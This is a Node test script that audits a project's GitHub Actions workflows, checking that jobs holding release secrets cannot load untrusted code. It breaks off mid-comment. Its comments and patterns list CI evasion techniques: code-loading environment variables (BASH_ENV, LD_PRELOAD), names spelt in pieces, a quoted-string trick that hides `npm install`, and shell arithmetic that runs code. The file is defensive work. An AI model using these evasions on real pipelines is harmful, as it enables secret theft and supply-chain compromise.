// Run with: node --test scripts/test-workflows.mjs
// Reads the workflows in .github/workflows and holds them to what the jobs that hold secrets rely on (#1092). Runs
// nothing and asks GitHub nothing. WORKFLOWS_ROOT names another checkout's top folder, to try the checks on an older one.
//
// Read as text, not with a YAML parser: none is among what this test can reach (CI's Scripts job installs nothing),
// and no dependency is added for it (#1118). So the reader follows the shape these files are written in, and refuses a
// workflow it cannot follow, naming the line, rather than read less of it than GitHub would.
//
// So every workflow is written in the shapes the reader reads, and each refusal names the line and ends with the shape
// to write instead (#1136; docs/development.md, CI).
//
// The rule: this test is never weaker than it was. main's test before #1118 is kept below as the floor (FLOOR): every
// check it made of the files, its regular expressions over a job's whole text and over the whole text of every script
// it finds included, changed only so that a comment at column 0 no longer ends a job. Left out are its four unit tests
// on fixed strings (of readPermissions, jobs, namesSecrets and withScripts), which hold no file to anything; the same
// functions here have unit tests of their own that ask more, so nothing is lost. The floor runs on the real files and on
// every planted fault beside the structured reading, and a change that either refuses fails. Each planted fault below
// must be caught for the fault it names, not by an unrelated refusal. Never weaken the floor to make the two agree.
//
// What the jobs that hold a key (any job given a secret, an environment or a token that can write, in any workflow:
// holdsAKey) are held to, beyond release.yml's own checks: only the actions on KEY_HOLDER_ACTIONS, by name, commit and
// inputs, and none given an env: of its own; no container: or services:; no env: written as one expression, nor an
// INPUT_ name set; nothing in the job, its workflow or a script it runs that sets or writes GITHUB_ENV, GITHUB_PATH,
// BASH_ENV, ENV or NODE_OPTIONS, nor a shell script or the job's YAML that sets PATH (LOADS_CODE says how each is
// matched, spelt in pieces too); no workflow's own defaults:; and every script they run followed, as `follow` does, or
// the test fails. No workflow may name a secret outside its jobs (its own env:, wherever it stands), which would give it
// to every job. The job that runs the copy of KEY_HOLDER_COPIES has no env: of its own, nor its workflow, runs no git
// command that writes, nor names git's folder, runs no program but those its entry lists and no function but those it
// names, defined before they are called, runs no login or interactive shell, and sets no GIT_ name, HOME or
// XDG_CONFIG_HOME, before that copy is read out of git's objects. Shell is read as bash and zsh both read it (readShell),
// and refused where they, or this reader, could read it otherwise; a step's own shell is bash. Comments are told by the
// file's kind (commentLines): only `#` in shell, so `//usr/bin/env` is a command, and only where the shell reads one,
// never inside a quoted string or a here-document; a module's and a Swift file's every line is read, comments too. A
// script run by its path is read as its `#!` line says, which is one of SHEBANGS, and one with none is refused. A
// variable names what runs only where it is on NAMED_BY_VARIABLES, written in double quotes, and its script gives it
// its value once, by a plain assignment at the top that runs before anything reads it, and names it nowhere else. A
// block has no indentation indicator. The step that removes the release's keys has no env:, defines no function, runs
// only the commands on REMOVAL_COMMANDS, and no `exit` but `exit 1`; its security and its rm -f run whatever came
// before, and its check that the keys are gone is as REMOVAL_CHECK holds it. A bare `permissions:`, with nothing under
// it, counts as a token that can write. No job of ci.yml or release.yml may wait longer than TIMEOUT_CEILINGS says.
//
// Still not caught, by this reading or the floor (the numbers are the items of #1160 left open):
// - A module that works out a program's name or its arguments as it runs (`execFileSync(tool, args)` with `tool` built
//   from strings), or a program at an absolute path given to child_process: neither reading sees the name. A module's
//   text is searched for package tools and for the names above, and refused if it loads a module by a name it does not
//   spell; check-release-build.mts starts its programs this way, after the keys are gone.
// - A program the job made, run from one of the system's folders (SYSTEM_FOLDERS, less the ones macOS links to the
//   data volume), which a job with sudo could write; one a module finds through a PATH it gives its child; or one
//   reached by `find -exec`, an alias, `hash -p` (outside the removal step) or another program this reader does not
//   know and the floor's search of the text does not find.
// - A name of LOADS_CODE put together as the script runs (`process.env["BASH_" + "ENV"]`, `${!name}`, a module's
//   `"BA" + "SH_ENV"`). Other variables that make a program load code (DYLD_INSERT_LIBRARIES, LD_PRELOAD, ZDOTDIR,
//   PERL5OPT, PYTHONSTARTUP), and a file a shell reads by itself (~/.zshenv, ~/.bashrc) written by an earlier step.
// - 5: lines that name `ENV:`, `PATH:` or `for … ENV` only in text are refused too (`echo "ENV: production"`), and a
//   shell line is read again without its quotes, which can only refuse more. Kept, by #1186 too: no real line is
//   refused by them, and narrowing them could let a real set through.
// - The copy of KEY_HOLDER_COPIES, if something not named in its step's words put a file in its place before it runs
//   (a name spelt in pieces, as above); and git's folder or state changed before it is read by a program other than
//   git, by a path its text does not spell (`.g""it`, an archive unpacked, a folder copied over the checkout).
// - The changes job's git reached by a program its entry allows, in a way its text does not spell: curl or a
//   redirection writing into git's folder by a path put together as it runs, or git's own configuration written into
//   the runner's home (`printf '[core]…' >>"$HOME/.gitconfig"`), which is not refused by name. curl's held words take
//   its other options from standard input (`--config -`), which the step's printf, allowed any words, gives: its output
//   and address could come from there, and printf's `\056git` spells no `.git`.
// - Shell read otherwise than bash and zsh read it, in a way this reader does not know: it was held to them by hand,
//   form by form (the security read of #1196), not by trying every form in them; bash 3.2, on macOS, was the bash
//   tried, not Ubuntu's bash 5. Code sh runs (dash on Ubuntu) is read as bash reads it but for `(( … ))` and `$'…'`,
//   which are refused there; Ubuntu's dash was not tried.
// - A name whose setter is given it put together as the script runs (`read "${p}X"`), which the search of the
//   script's text for the name does not find; and a function or a trap of a caller that sources the script. A declarer
//   that sets names by a pattern or a name it puts together is caught where the script's text, put together as the
//   shell does (no quotes, backslashes or line continuations), holds `typeset`, `declare`, `local`, `export`,
//   `readonly`, `integer`, `float` or `private` as a word, after any word and inside any string (a trap's, `sh -c`'s),
//   followed on its line by an option cluster holding `m`, a word with `=` whose name part is not a plain name, or a
//   word that is an expansion (`"$@"`); or holds `alias` as a word: then the script resolves no name. Not caught: such
//   a declarer reached by a name the text does not spell, as zsh's `functions -c`, `enable` or `disable` could give
//   it (the third read of #1196). What an honest edit meets: in build.sh or release.sh, a line where one of those words
//   is followed by a word holding `$`, `*`, `?` or `[`, even inside a string (`echo "local copy: $dir"`), or the word
//   `alias` anywhere outside a comment, makes `"$NODE"` or `"$SPARKLE_BIN"` fail as "a command whose name this check
//   cannot resolve". Write the text without that word (`echo "copy: $dir"`), or put it in a comment, and never
//   `alias`; a declarer of a plain name (`local x=$1`) is fine. A declarer with `)`, `;`, `&` or `|` right after it
//   is passed over (build.sh's `echo local).$(date …)`) only in a script zsh runs, which stops there; bash goes on to
//   the next word and sets it (`declare ")" "${p}DE=./x"`), so a bash script, if one is ever put on
//   NAMED_BY_VARIABLES, is read without that skip, and a line like build.sh's leaves its names unresolved (#1217).
// - Code kept in a variable's value and run by an expansion, `eval` without the word: bash runs the `$(cmd)` of
//   `x='a[$(cmd)]'` where `(( x ))`, `$(( x ))` or `[[ $x -eq 0 ]]` reads it as a number; zsh's `${(e)x}`; bash 5's
//   `${x@P}`. Not looked for (the delta read of #1196).
// - The floor, main's test, still leaves out of a job's text every line starting `#`, and out of a module's the lines
//   it takes for comments, as main's did: the structured reading above reads those lines (#1186).
// - 14: folders macOS links to the data volume, as read from /usr/share/firmlinks (DATA_FOLDERS): first from one
//   version, then compared with macOS 27.2.1's, which links the same folders under SYSTEM_FOLDERS (#1186). GitHub's
//   macos-26 image was not read, and could link another; reading it needs a run on it.
// - A `cd` before a relative path: a script's paths are read from the folder its step runs in, not from where an
//   earlier `cd` of the same script left it. The script's own folder from `$0` after a `cd` (or a `.` or `source`) is
//   refused.
// - Shell this reader does not know and reads as something else, though it refuses what it can tell it cannot read (a
//   `case` inside `$( … )` at a command's start or after a keyword, a `(` right after a word, among an array's
//   elements too: zsh's glob qualifiers, extended globs, `=( … )`): zsh's other expansions, an alias, a command that
//   runs only on some branch of an `if`.
// - GitHub's own handling of the shapes refused here is inferred from YAML and the runner's parser, not tried. A bare
//   `permissions:` is read from the schema of GitHub's workflow parser (actions/languageservices, workflow-v1.0.json),
//   which has no empty value among its forms, so GitHub would refuse the workflow; that was not tried either (#1186).
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { createHash } from 'node:crypto';
import { mkdtempSync, readdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, posix } from 'node:path';
import { test } from 'node:test';
import { fileURLToPath } from 'node:url';

const root = process.env.WORKFLOWS_ROOT || fileURLToPath(new URL('..', import.meta.url));
const folder = join(root, '.github', 'workflows');
const workflows = readdirSync(folder).filter(name => /\.ya?ml$/.test(name)).sort();
const read = name => readFileSync(join(folder, name), 'utf8');
const readWorkflow = read;
/** A file of the checkout by its path from the top, or null when there is none. */
const readOr = path => {
	try {
		return readFileSync(join(root, path), 'utf8');
	} catch {
		return null;
	}
};

// A step's `uses:`, as the first key of a step or a later one; never a comment that happens to hold the word.
const USES = /^\s*(?:-\s+)?uses:\s*(\S+)(.*)$/;

/** The keys GitHub takes on a step. */
const STEP_KEYS = new Set(['name', 'id', 'if', 'uses', 'run', 'shell', 'with', 'env', 'working-directory', 'continue-on-error', 'timeout-minutes']);
/** The reusable workflows a job may call (`uses:` at a job's level). None is used, and this reader does not follow
 * one: a called workflow's own jobs could name the release environment. */
const REUSABLE_WORKFLOWS = [];

/** The keys GitHub takes on a job. */
const JOB_KEYS = new Set([
	'name', 'permissions', 'needs', 'if', 'runs-on', 'snapshot', 'environment', 'concurrency', 'outputs', 'env', 'defaults',
	'steps', 'timeout-minutes', 'strategy', 'continue-on-error', 'container', 'services', 'uses', 'with', 'secrets',
]);

// The start of a line as YAML reads it: its indentation, the dashes of list items, and a plain key with its colon.
const LINE_START = /^( *(?:-[ \t]+)*)(?:([A-Za-z_][\w.-]*|"[^"]*"|'[^']*')[ \t]*:(?=[ \t]|$)[ \t]*)?/;

/** Where a line's comment starts: a `#` at the start of the line or after white space, outside a quoted value; the
 * line's length when it has none. A quote counts only where a value starts with it: in a plain value it is a character
 * like any other, and ` #` there starts a comment. */
function commentAt(line) {
	let i = LINE_START.exec(line)[0].length;
	const quote = line[i];
	if (quote === '"' || quote === "'") {
		for (i++; i < line.length; i++) {
			if (quote === '"' && line[i] === '\\') i++;
			else if (line[i] === quote && quote === "'" && line[i + 1] === "'") i++;
			else if (line[i] === quote) break;
		}
		// A quoted value that goes on to the next line has no comment on this one.
		if (i >= line.length) return line.length;
	}
	for (; i < line.length; i++) if (line[i] === '#' && (i === 0 || /\s/.test(line[i - 1]))) return i;
	return line.length;
}

/** A line without its comment or the white space at its end. */
const bare = line => line.slice(0, commentAt(line)).trimEnd();

/** The lines YAML reads as structure: those of a block scalar (`run: |`, `>`) are left out, being a script's text. A
 * block starts only where `|` or `>` is a key's or a list item's whole value, its comment taken off, never on a comment
 * (#1118); it holds the lines indented deeper than the key (or the dash) it belongs to. */
function structuralLines(text) {
	const out = [];
	let block = null;
	text.split('\n').forEach((line, i) => {
		const indent = /^ */.exec(line)[0].length;
		if (block !== null) {
			if (line.trim() === '' || indent > block) return;
			block = null;
		}
		out.push({ line, number: i + 1 });
		const start = LINE_START.exec(bare(line));
		if (!/^[|>][-+0-9]*$/.test(bare(line).slice(start[0].length))) return;
		if (start[2] !== undefined) block = start[1].length;
		else if (start[1].includes('-')) block = start[1].lastIndexOf('-');
	});
	return out;
}

// A one-line flow sequence of plain or quoted scalars, such as `[main]` or `["v*"]`: what the workflows use, which can
// hold no key.
const FLAT_FLOW = /^\[\s*(?:(?:[\w.*/-]+|"[^"\\]*"|'[^']*')\s*(?:,\s*(?:[\w.*/-]+|"[^"\\]*"|'[^']*')\s*)*)?\]$/;

/** The shape to write a long value in, which every refusal of one names. */
const BLOCK = 'a block: `key: >-` (or `|` for a script), with its text on the lines below, indented deeper than the key';

/** Why a line outside a block scalar's text is not one of the shapes this reader knows, or null when it is: a plain key
 * (`key:` or `- key:`, one space after the dash) with no value, a block (`|`, `>`), `{}`, a flat flow sequence, a quoted
 * value closed on its line, or a plain value; or a plain list item. Refused: a quoted or explicit key, a space before a
 * colon, a list item spaced another way, any other flow mapping or sequence, an anchor, alias or tag, and a value that
 * goes on to the next line. YAML reads each of those as structure this reader would not see. */
function shapeFault(line) {
	const text = bare(line);
	const key = /^ *(?:- )?[A-Za-z_][\w.-]*:(?: +(.*))?$/.exec(text);
	const item = key ? null : /^ *- ([^\s-].*)$/.exec(text);
	if (!key && !item) {
		return 'a line this reader does not follow: a key quoted, explicit or with a space before its colon, a list item spaced another way, or a value carried on from the line above; '
			+ `write \`key: value\` with a plain key and one space after its colon, a list item as \`- value\`, and a value too long for one line (an \`if:\` among them) as ${BLOCK}`;
	}
	const value = (key ? key[1] : item[1]) ?? '';
	// A flow mapping first: `- { os: x }` is one, not a key quoted or spaced another way (#1136).
	if (item && value.startsWith('{')) return `a list item written as a flow mapping (- { … }), which this reader does not follow; write it as \`- key: value\` with its other keys on the lines below, lined up with the first`;
	if (item && /^[?:]|: |:$/.test(value)) return 'a list item this reader does not follow: a key quoted, explicit or with a space before its colon; write it as `- key: value`, with a plain key and one space after its colon, and its other keys on the lines below, lined up with the first';
	// A block's indentation indicator (`|2`) makes YAML take away that indentation, where this reader takes away the
	// least it finds: a here-document of a script would end elsewhere (the security read of #1196).
	if (/^[|>][-+0-9]*$/.test(value) && /\d/.test(value)) return 'a block with an indentation indicator (|2), from which YAML takes away another indentation than this reader does; write `|`, `|-` or `|+`, with the text indented as it is to be read';
	if (value === '' || value === '{}' || /^[|>][-+0-9]*$/.test(value)) return null;
	if (value.startsWith('[')) return FLAT_FLOW.test(value) ? null : 'a flow sequence this reader does not follow: nested, holding a mapping, or over several lines; write the list as a block, one `- item` per line below its key';
	if (value.startsWith('{')) return 'a flow mapping ({ … }), which this reader does not follow; write it as a block, one `key: value` per line below its key, indented two spaces deeper (`with:`, then `  node-version: 26` below it)';
	if (/^[&*!?%@`|>]/.test(value)) return 'an anchor, an alias, a tag or an indicator this reader does not follow; write the value out in full where it is used, and quote a value that starts with one of & * ! ? % @ ` | >';
	if (value.startsWith('"')) return /^"(?:[^"\\]|\\.)*"$/.test(value) ? null : `a quoted value over several lines or with more after it; close the quote on the same line, or write the value as ${BLOCK}`;
	if (value.startsWith("'")) return /^'(?:[^']|'')*'$/.test(value) ? null : `a quoted value over several lines or with more after it; close the quote on the same line, or write the value as ${BLOCK}`;
	if (/: |:$/.test(value)) return `a plain value holding ": ", which YAML does not take; quote the value, or write it as ${BLOCK}`;
	return null;
}

/** A YAML anchor (`&name`) or alias (`*name`) where YAML would read one: at the start of a value or an item, or after
 * `[`, `{` or `,`. An alias copies what its anchor holds, a secret or a permission included, into another job without
 * its text naming it there. */
const ANCHOR = /(?:^\s*|[:\-[{,]\s*)[&*][A-Za-z0-9_-]+/;
const anchors = text =>
	structuralLines(text)
		.filter(({ line }) => !/^\s*#/.test(line))
		.filter(({ line }) => ANCHOR.test(line.replace(/\s#.*$/, '').replace(/(["'])(?:(?!\1).)*\1/g, '""')))
		.map(({ line, number }) => `${number}: ${line.trim()}`);

/** A workflow's jobs, by name, each with the lines of its body and the line number of the first. A job's body runs from
 * the line after its key to the next job's key or the end of `jobs:`, whatever the indentation of the comments and
 * blank lines between (#1118). Also every way the text strays from the shape this reader follows, each naming its line:
 * there, the reader could read less of a job than GitHub does, so it refuses the workflow instead. */
function readJobs(text) {
	const lines = text.split('\n');
	const faults = [];
	// The line, then why it is refused, ending with the shape to write instead (#1136).
	const fault = (number, why) => faults.push(`line ${number}: ${lines[number - 1].trim()}: ${why}`);
	// YAML also breaks lines at a lone CR, U+0085, U+2028 and U+2029, where this reader would see none (#1118).
	lines.forEach((line, i) => {
		if (/[\r\u0085\u2028\u2029]/.test(line)) fault(i + 1, 'a line break other than LF (CR, U+0085, U+2028 or U+2029), which this reader does not follow; save the file with LF line ends only');
	});
	const structural = structuralLines(text).filter(({ line }) => line.trim() !== '');
	for (const { line, number } of structural) {
		if (/^\s*/.exec(line)[0].includes('\t')) fault(number, 'indented with a tab, which YAML does not take and this reader cannot measure; indent with spaces');
		else if (!line.trimStart().startsWith('#')) {
			const why = shapeFault(line);
			if (why) fault(number, why);
		}
	}
	for (const anchor of anchors(text)) faults.push(`line ${anchor}: a YAML anchor or alias; write the value out in full where it is used`);
	// The top level: plain keys, each once. Not a second document, a directive, a quoted or explicit key.
	const top = structural.filter(({ line }) => /^\S/.test(line) && !line.startsWith('#'));
	const keys = new Set();
	for (const { line, number } of top) {
		const key = /^([\w-]+):(?:\s|$)/.exec(line)?.[1];
		if (!key) fault(number, 'a line at the top level this reader does not follow (a second document, a directive, a quoted or explicit key); write each top-level key once, plain, at column 0, as `key:`, all in one document');
		else if (keys.has(key)) fault(number, `${key} given twice; give each top-level key once, with all it holds below it`);
		else keys.add(key);
	}
	const found = new Map();
	const start = top.find(({ line }) => /^jobs:/.test(line));
	if (!start) return { faults: [...faults, 'no jobs: at the top level: add `jobs:` at column 0, with each job below it'], found, outside: text, around: text };
	if (!/^jobs:\s*(#.*)?$/.test(start.line)) fault(start.number, 'jobs written on one line; write `jobs:` alone on its line, with each job below it as `  name:`');
	const end = top.find(({ number }) => number > start.number)?.number ?? lines.length + 1;
	// Every line not in the jobs, top-level keys after them included.
	const outside = lines.filter((_, i) => i + 1 < start.number || i + 1 >= end).join('\n');
	// The same, each line where it stands in the file, the jobs' lines left empty.
	const around = lines.map((line, i) => (i + 1 < start.number || i + 1 >= end ? line : '')).join('\n');
	let current = null;
	let key = null;
	let firstStep = false;
	let stepKeys = null;
	for (const { line, number } of structural) {
		if (number <= start.number || number >= end || /^\s*#/.test(line)) continue;
		const indent = /^ */.exec(line)[0].length;
		if (indent === 2) {
			const name = /^ {2}([\w-]+):\s*(#.*)?$/.exec(line)?.[1];
			key = null;
			if (!name) {
				fault(number, 'a job written in a form this reader does not follow (on one line, quoted, explicit); write it as `  name:`, two spaces in, a plain name with nothing after its colon, and its keys on the lines below, four spaces in');
				current = null;
				continue;
			}
			if (found.has(name)) fault(number, `the job ${name} given twice; give each job a name of its own`);
			found.set(name, (current = { first: number + 1, keys: new Set() }));
			continue;
		}
		const first = firstStep;
		firstStep = false;
		if (!current) fault(number, 'a line of jobs that belongs to no job this reader can name; put it under a job, `  name:`, four spaces in');
		else if (indent < 4) fault(number, "indented less than a job's keys; indent a job's keys four spaces");
		else if (indent === 4) {
			key = /^ {4}([a-z][\w-]*):(?:\s|$)/.exec(line)?.[1] ?? null;
			if (!key) fault(number, "a job's key written in a form this reader does not follow (quoted, explicit, a list item); write it as `    key:`, four spaces in, a plain key, not a list item");
			else if (!JOB_KEYS.has(key)) fault(number, `${key}, which is no key of a job; use one of the keys GitHub takes on a job: ${[...JOB_KEYS].join(', ')}`);
			else if (current.keys.has(key)) fault(number, `${key} given twice in one job; give each key of a job once, with all it holds below it`);
			else current.keys.add(key);
			if (key === 'uses' && !REUSABLE_WORKFLOWS.includes(value(line.replace(/^ {4}uses:/, '')))) {
				fault(number, 'a job that runs a reusable workflow, which this reader does not follow; write its steps in this workflow, or add the called workflow to REUSABLE_WORKFLOWS together with a reading of it');
			}
			firstStep = key === 'steps';
		} else if (!key) fault(number, "deeper than a job's keys, which are four spaces in, with no key of the job above it; put it below the key it belongs to, `    key:`");
		else if (key === 'steps' && indent <= 8) {
			// A step is `      - key:`, its other keys `        key:`, each a key a step has, each once.
			const item = /^ {6}- ([a-z][\w-]*):(?: |$)/.exec(line);
			const own = /^ {8}([a-z][\w-]*):(?: |$)/.exec(line);
			if (item) stepKeys = new Set();
			const name = (item ?? own)?.[1];
			if (!name || (first && !item) || !stepKeys) fault(number, 'a step this reader does not follow: not `      - key:` with its other keys at eight spaces; write a step as `      - name: …` (six spaces, a dash, one space, a plain key) with its other keys on the lines below, eight spaces in, each `key: value`');
			else if (!STEP_KEYS.has(name)) fault(number, `${name}, which is no key of a step; use one of the keys GitHub takes on a step: ${[...STEP_KEYS].join(', ')}`);
			else if (stepKeys.has(name)) fault(number, `${name} given twice in one step; give each key of a step once`);
			else stepKeys.add(name);
		}
	}
	// Each job's lines: everything up to the next job's key, comments and blank lines at any indentation included.
	const starts = [...found.values()].map(job => job.first - 1).concat(end).sort((a, b) => a - b);
	for (const job of found.values()) {
		const next = starts.find(line => line > job.first - 1);
		job.body = lines.slice(job.first - 1, next - 1);
	}
	return { faults, found, outside, around };
}

/** The jobs of a workflow: each job's own text, `needs`, `permissions` (an object of scope to access, or null when the
 * job has none of its own) and `environment`. Throws, naming each line, for a workflow the reader cannot follow. */
function jobs(text) {
	const { faults, found } = readJobs(text);
	if (faults.length) throw new Error(`the reader cannot follow this workflow, so it refuses it:\n  ${faults.join('\n  ')}`);
	return new Map([...found].map(([name, { body, first }]) => [name, job(body, first)]));
}

function job(body, first) {
	const text = body.join('\n');
	const permissions = readPermissions(body);
	// The job's own lines only, comments left out, so that a comment naming a secret or a command does not count.
	// Trailing comments stay: ` # ` inside a quoted shell argument is no comment. Nor is a line of a script starting `#`
	// inside a quoted string, nor one of a block's text (#1186).
	const comments = yamlComments(text);
	const code = body.filter((_, i) => !comments[i]).join('\n');
	return { text, code, body, first, needs: readNeeds(body), permissions, environment: readEnvironment(body), secrets: namesSecrets(text) };
}

const value = line => line.replace(/(^|\s)#.*$/, '').trim();

/** A job's `needs`: one name, a flow list or a block list. */
function readNeeds(body) {
	const at = body.findIndex(line => /^ {4}needs:/.test(line));
	if (at < 0) return [];
	const inline = value(body[at].replace(/^ {4}needs:/, ''));
	if (inline) return inline.replace(/[[\]"']/g, '').split(',').map(s => s.trim()).filter(Boolean);
	const list = [];
	for (const line of body.slice(at + 1)) {
		if (/^\s*(#.*)?$/.test(line)) continue;
		const item = /^ {6}-\s+(["']?)([\w-]+)\1\s*(#.*)?$/.exec(line);
		if (!item) break;
		list.push(item[2]);
	}
	return list;
}

/** A job's `environment`: its name, given as a value or as `name:` under it, or null when the job has none. Any other
 * form comes back as a name no check expects, so that it counts as an environment and can never pass as none. */
function readEnvironment(body) {
	const at = body.findIndex(line => /^ {4}environment:/.test(line));
	if (at < 0) return null;
	const inline = value(body[at].replace(/^ {4}environment:/, ''));
	const plain = /^(["']?)([\w-]+)\1$/.exec(inline)?.[2];
	if (plain) return plain;
	const named = inline ? /^\{\s*name:\s*(["']?)([\w-]+)\1\s*\}$/.exec(inline) : /^ {6}name:\s*(["']?)([\w-]+)\1\s*(#.*)?$/.exec(body[at + 1] ?? '');
	return named?.[2] ?? `unreadable: ${body[at].trim()}`;
}

/** A job's `permissions:`, as an object of scope to access, or null when the job has none of its own. Read in every
 * form GitHub takes: a block (at any depth, with comments and blank lines in it), flow style `{ contents: write }`,
 * `read-all` or `write-all` (as `{ '*': 'read' }` or `{ '*': 'write' }`), quoted keys and values. Anything else it
 * finds there counts as `write`, under a key that says what could not be read, so that a form this reader does not
 * know can never pass as less than it is: among them an explicit key (`? permissions`), the key given twice, and a
 * line indented with a tab, each of which GitHub refuses (#1118). */
function readPermissions(body) {
	const key = /^ {4}(["']?)permissions\1\s*:/;
	const ats = body.flatMap((line, i) => (key.test(line) ? [i] : []));
	const permissions = {};
	if (body.some(line => /^ {4}\?(\s|$)/.test(line))) permissions['unreadable: an explicit key (?)'] = 'write';
	const structure = structuralLines(body.join('\n')).map(({ line }) => line);
	if (structure.some(line => /^\s*/.exec(line)[0].includes('\t') && line.trim())) permissions['unreadable: a line indented with a tab'] = 'write';
	if (ats.length > 1) permissions['unreadable: permissions given twice'] = 'write';
	if (ats.length === 0) return Object.keys(permissions).length ? permissions : null;
	const at = ats[0];
	const pair = /^(["']?)([\w-]+)\1\s*:\s*(["']?)([\w-]+)\3$/;
	const add = text => {
		const entry = pair.exec(text.trim());
		if (entry) permissions[entry[2]] = entry[4];
		else permissions[`unreadable: ${text.trim()}`] = 'write';
	};
	const inline = body[at].replace(key, '').replace(/(^|\s)#.*$/, '').trim();
	if (inline) {
		const flow = /^\{(.*)\}$/.exec(inline);
		const all = /^(["']?)(read|write)-all\1$/.exec(inline);
		if (flow) flow[1].split(',').filter(part => part.trim()).forEach(add);
		else if (all) permissions['*'] = all[2];
		else permissions[`unreadable: ${inline}`] = 'write';
		return permissions;
	}
	// A comment or a blank line inside the block does not end it; a line indented no deeper than the key does.
	let entries = 0;
	for (const line of body.slice(at + 1)) {
		if (/^\s*(#.*)?$/.test(line)) continue;
		entries++;
		if (/^\s*/.exec(line)[0].includes('\t')) {
			permissions[`unreadable: ${line.trim()}`] = 'write';
			continue;
		}
		if (!/^ {5,}\S/.test(line)) {
			entries--;
			break;
		}
		add(line.replace(/\s#.*$/, ''));
	}
	// `permissions:` with nothing under it is YAML's null, not `{}`. GitHub's workflow schema has no such form (#1186),
	// so it would refuse the workflow; not tried, and counted as write whatever it does (#1160).
	if (!entries) permissions['unreadable: permissions: with nothing under it'] = 'write';
	return permissions;
}

/** Whether `text` gives a job any secret: `secrets` anywhere inside an expression (secrets.X, secrets['X'],
 * toJSON(secrets), over several lines too), or a reusable workflow's `secrets: inherit`. Read on the text as written,
 * comments included: GitHub expands an expression on any line of a `run:` block, a shell comment's too, and a YAML
 * comment that holds one only makes this answer yes, never no. */
function namesSecrets(text) {
	// GitHub reads the names in an expression whatever their case (`${{ SECRETS.X }}`).
	return /\$\{\{(?:(?!\}\})[\s\S])*?\bsecrets\b/i.test(text) || /^\s*secrets:\s*inherit\b/im.test(text);
}

/** Every job `name` waits for, directly or through others. */
function before(all, name, seen = new Set()) {
	for (const need of all.get(name)?.needs ?? []) {
		if (!seen.has(need)) {
			seen.add(need);
			before(all, need, seen);
		}
	}
	return seen;
}

/** A job's steps, each as its own text. */
const steps = j => j.text.split(/\n(?= {6}- )/).slice(1);

// Every program that installs packages, builds them or runs one from the registry, by name or by path, up to the end of
// its command. An allow-list, not a list of what runs scripts: where the keys are, the one command allowed is `npm ci`
// with --ignore-scripts (build.sh's), so npm exec, npm it, install-test, rebuild, update, a package's own scripts, npx,
// yarn, pnpm, bun, node-gyp and corepack are all refused, and so is anything npm adds later. Not seen: npm reached
// some other way, such as `node …/npm-cli.js` or a variable holding its path.
const PACKAGE_TOOLS = /(?<![\w.-])(?:npm|npx|yarn|pnpm|pnpx|bun|bunx|node-gyp|corepack)(?![\w.-])[^\n;&|)]*/g;
const withScripts = code =>
	(code.match(PACKAGE_TOOLS) ?? []).filter(command => !/^npm\s+ci\b(?=[^\n]*\s--ignore-scripts(?:=true)?(?![=\w-]))/.test(command));

// The files whose comments are `//` and `/* … */`: JavaScript, TypeScript and Swift. In any other (shell, a workflow's
// text, Python) only `#` starts one: `//usr/bin/env npm install` is a command in shell (#1136).
const SLASH_COMMENTS = /\.(?:mjs|mts|cjs|cts|js|ts|swift)$/;

/** Whether each line of `text` is a whole-line comment, which runs nothing. With `slashes`, a line starting `//`, one
 * starting `/*` with nothing after its `*\/`, a line starting `*` inside such a comment, and a first line `#!`;
 * otherwise a line starting `#` where the shell reads a comment: not one inside a quoted string over several lines, nor
 * a line of a here-document's text, which `echo "a` / `#"; npm install; echo "` would hide (#1186), and none at all in
 * text the shell reader cannot read to its end. Never more lines than the rule before #1136 (any line starting `#`,
 * `//`, `/*` or `*`), so a reading that used that rule is never weakened by this one. */
function commentLines(text, slashes) {
	let block = false;
	let starts = null;
	let offset = 0;
	return text.split('\n').map((line, i) => {
		const t = line.trimStart();
		const at = offset + line.length - t.length;
		offset += line.length + 1;
		if (!slashes) {
			if (!t.startsWith('#')) return false;
			if (!starts) {
				try {
					starts = new Set(readShell(text).comments);
				} catch {
					starts = new Set();
				}
			}
			return starts.has(at);
		}
		if (i === 0 && t.startsWith('#!')) return true;
		if (t.startsWith('//')) return true;
		const opens = !block && t.startsWith('/*');
		if (!opens && !block) return false;
		const close = t.indexOf('*/', opens ? 2 : 0);
		if (close < 0) {
			block = true;
			return opens || t.startsWith('*');
		}
		block = false;
		return (opens || t.startsWith('*')) && t.slice(close + 2).trim() === '';
	});
}

/** Whether each line of a workflow's text, or of a job's, is a comment: a line of its structure starting `#`, which YAML
 * reads as one, or a line of a `run: |` script the shell reads as one (`commentLines`). Never a line of another block's
 * text, nor a line of a script inside a quoted string or a here-document (#1186). */
function yamlComments(text) {
	const lines = text.split('\n');
	const structural = new Set(structuralLines(text).map(({ number }) => number - 1));
	const out = lines.map((line, i) => structural.has(i) && /^\s*#/.test(line));
	lines.forEach((line, i) => {
		const start = structural.has(i) ? LINE_START.exec(bare(line)) : null;
		if (start?.[2] !== 'run' || !/^\|[-+0-9]*$/.test(bare(line).slice(start[0].length))) return;
		let end = i + 1;
		while (end < lines.length && !structural.has(end)) end++;
		const block = lines.slice(i + 1, end);
		const indent = Math.min(...block.filter(text => text.trim()).map(text => /^ */.exec(text)[0].length));
		commentLines(block.map(text => text.slice(indent)).join('\n'), false).forEach((comment, k) => {
			out[i + 1 + k] = comment;
		});
	});
	return out;
}

/** A script's text without its whole-line comments, which run nothing, by its kind (`commentLines`). */
const codeOf = (text, slashes) => {
	const comments = commentLines(text, slashes);
	return text.split('\n').filter((_, i) => !comments[i]).join('\n');
};

// ---------------------------------------------------------------------------------------------------------------------
// Reading shell code, closely enough to find every script of the repository it runs (#1118).

const SHELL_OPERATORS = ['&>>', '<<<', '<<-', ';;&', '&&', '||', ';;', ';&', '|&', '&>', '>>', '<<', '<>', '>&', '<&', '>|', ';', '&', '|', '(', ')', '<', '>'];
const REDIRECTS = new Set(['&>>', '<<<', '<<-', '&>', '>>', '<<', '<>', '>&', '<&', '>|', '<', '>']);

/** Shell code as bash and zsh read it, for this check: its words and operators, in units, one for the code itself and
 * one for each command substitution (`$(…)`, backticks), process substitution and unquoted here-document's
 * substitutions, since the shell runs those too. Quotes, escapes, comments, `${…}`, `$((…))`, `((…))`, an array's
 * elements and here-documents' text are read as such, never as commands. Throws, with the offset, for code it cannot
 * read to the end: a quote, a substitution or a here-document never closed. `comments` holds the offset of each `#`
 * the shell reads as the start of a comment (#1186).
 *
 * Read as bash and zsh both read it, and refused where they read it otherwise, or where this reader could read it
 * otherwise than they do (the security read of #1196): inside double quotes and a here-document's text only `$(` and
